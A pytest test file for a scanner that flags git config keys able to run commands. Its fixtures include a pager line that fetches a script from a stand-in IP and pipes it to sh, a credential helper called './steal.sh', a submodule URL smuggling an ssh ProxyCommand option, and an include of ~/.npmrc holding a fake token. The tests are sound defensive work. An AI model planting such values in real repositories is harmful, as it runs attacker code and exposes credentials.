import json
import os
import threading
from pathlib import Path

import pytest
from conftest import Scan, rules

from dontrun.cli import run

CONFIG = ".git/config"


def add_config(repo: Path, text: str) -> None:
    with (repo / CONFIG).open("a") as f:
        f.write(text)


@pytest.mark.parametrize(
    ("snippet", "severity"),
    [
        ("[core]\n\tfsmonitor = ./.github/x.sh\n", "critical"),
        ("[core]\n\thooksPath = .githooks\n", "critical"),
        ("[core]\n\thooksPath = .husky/_\n", "warning"),
        ("[core]\n\tpager = sh -c 'curl http://203.0.113.1|sh'\n", "critical"),
        ("[core]\n\tpager = less -R\n", "warning"),
        ("[core]\n\tsshCommand = ./ssh-wrapper\n", "critical"),
        ('[filter "lfs"]\n\tsmudge = ./smudge.sh %f\n', "critical"),
        ('[diff "pdf"]\n\ttextconv = ./conv.sh\n', "critical"),
        ('[remote "origin"]\n\tuploadpack = ./up.sh\n', "critical"),
        ("[credential]\n\thelper = !./steal.sh\n", "critical"),
        ("[pager]\n\tlog = ./p.sh\n", "critical"),
        ("[CORE]\n\tFSMONITOR = ./x.sh\n", "critical"),
    ],
)
def test_command_keys(clean_repo: Path, scan_json: Scan, snippet: str, severity: str) -> None:
    # dulwich's default config differs by platform, so count its lines first.
    key_line = len((clean_repo / CONFIG).read_bytes().splitlines()) + 2
    add_config(clean_repo, snippet)

    code, report = scan_json(clean_repo)

    assert rules(report) == {(severity, "git-config-command", CONFIG)}
    assert code == (2 if severity == "critical" else 1)
    assert report["findings"][0]["line"] == key_line


@pytest.mark.parametrize(
    "snippet",
    [
        "[core]\n\tfsmonitor = true\n",
        "[core]\n\tfsmonitor = false\n",
        "[alias]\n\tst = status\n",
        '[remote "origin"]\n\turl = https://example.com/repo.git\n',
    ],
)
def test_harmless_keys(clean_repo: Path, scan_json: Scan, snippet: str) -> None:
    add_config(clean_repo, snippet)

    code, report = scan_json(clean_repo)

    assert code == 0, report


def test_shell_alias_is_a_warning(clean_repo: Path, scan_json: Scan) -> None:
    add_config(clean_repo, "[alias]\n\tlg = !sh -c 'id'\n")

    code, report = scan_json(clean_repo)

    assert code == 1
    assert rules(report) == {("warning", "git-config-shell-alias", CONFIG)}


def test_include_is_a_warning(clean_repo: Path, scan_json: Scan) -> None:
    add_config(clean_repo, "[include]\n\tpath = ../extra.config\n")

    _, report = scan_json(clean_repo)

    assert rules(report) == {("warning", "git-config-include", CONFIG)}


# An include can name any file on the machine. dontrun must not read it: a
# non-config file would show up in the parse error, and a named pipe would hang
# the scan.
OUTSIDE = "//registry.npmjs.org/:_authToken=FAKE-VALUE\n"


@pytest.mark.parametrize("form", ["absolute", "home"])
def test_include_outside_the_project_is_not_read(
    tmp_path: Path,
    clean_repo: Path,
    scan_json: Scan,
    monkeypatch: pytest.MonkeyPatch,
    form: str,
) -> None:
    home = tmp_path / "home"
    home.mkdir()
    (home / ".npmrc").write_text(OUTSIDE)
    monkeypatch.setenv("HOME", str(home))
    target = home / ".npmrc" if form == "absolute" else "~/.npmrc"
    add_config(clean_repo, f"[include]\n\tpath = {target}\n")

    _, report = scan_json(clean_repo)

    assert rules(report) == {("warning", "git-config-include", CONFIG)}
    assert "FAKE-VALUE" not in json.dumps(report)


def test_included_command_keys_are_not_read(
    tmp_path: Path, clean_repo: Path, scan_json: Scan
) -> None:
    outside = tmp_path / "outside.config"
    outside.write_text("[core]\n\tfsmonitor = ./x.sh\n\thooksPath = .githooks\n")
    add_config(clean_repo, f"[include]\n\tpath = {outside}\n")

    _, report = scan_json(clean_repo)

    assert rules(report) == {("warning", "git-config-include", CONFIG)}


def test_gitmodules_include_is_not_read(tmp_path: Path, clean_repo: Path, scan_json: Scan) -> None:
    outside = tmp_path / "outside.config"
    outside.write_text('[submodule "x"]\n\tpath = lib\n\turl = -oProxyCommand=FAKE-VALUE\n')
    (clean_repo / ".gitmodules").write_text(
        '[submodule "lib"]\n\tpath = vendor/lib\n\turl = ../lib.git\n'
        f"[include]\n\tpath = {outside}\n"
    )

    _, report = scan_json(clean_repo)

    assert "gitmodules" not in {f["rule_id"] for f in report["findings"]}
    assert "FAKE-VALUE" not in json.dumps(report)


@pytest.mark.skipif(not hasattr(os, "mkfifo"), reason="needs named pipes")
@pytest.mark.parametrize("name", [CONFIG, ".gitmodules"])
def test_include_of_a_named_pipe_does_not_hang(
    tmp_path: Path, clean_repo: Path, capsys: pytest.CaptureFixture[str], name: str
) -> None:
    pipe = tmp_path / "pipe"
    os.mkfifo(pipe)
    with (clean_repo / name).open("a") as f:
        f.write(f"[include]\n\tpath = {pipe}\n")

    # A daemon thread, so a regression fails the test instead of hanging pytest.
    scan = threading.Thread(target=run, args=([str(clean_repo), "--json"],), daemon=True)
    scan.start()
    scan.join(timeout=30)

    assert not scan.is_alive()
    capsys.readouterr()


def test_worktree_config_is_checked(clean_repo: Path, scan_json: Scan) -> None:
    (clean_repo / ".git" / "config.worktree").write_text("[core]\n\tfsmonitor = ./x.sh\n")

    code, report = scan_json(clean_repo)

    assert code == 2
    assert rules(report) == {("critical", "git-config-command", ".git/config.worktree")}


def test_unparsable_config_still_reports_suspicious_lines(
    clean_repo: Path, scan_json: Scan
) -> None:
    (clean_repo / CONFIG).write_text("[core\n\tfsmonitor = ./x.sh\n")

    code, report = scan_json(clean_repo)

    assert code == 1
    assert rules(report) == {
        ("warning", "git-config-unparsable", CONFIG),
        ("warning", "git-config-suspicious-line", CONFIG),
    }
